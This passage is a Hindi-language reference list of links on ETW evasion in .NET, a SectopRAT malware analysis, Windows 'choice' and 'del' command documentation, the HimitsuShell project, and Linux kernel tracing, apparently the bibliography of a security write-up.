- [5] [अपने .NET को छिपाना - ETW (Adam Chester / XPN)](https://blog.xpnsec.com/hiding-your-dotnet-etw/)
- [6] [FortiGuard Labs – वैध सॉफ़्टवेयर में एम्बेड किए गए SectopRAT के एक वैरिएंट का खुलासा](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [7] [Microsoft Learn – choice कमांड](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/choice)
- [8] [Microsoft Learn – del कमांड](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/del)
- [9] [HimitsuShell README](https://github.com/HimitsuShell/HimitsuShell)
- [10] [HimitsuShell बिल्ड स्क्रिप्ट](https://github.com/HimitsuShell/HimitsuShell/blob/main/inside_container/compile.sh)
- [11] [Linux कर्नेल इवेंट हिस्टोग्राम और सिस्टम कॉल ट्रेसिंग](https://docs.kernel.org/trace/histogram.html)
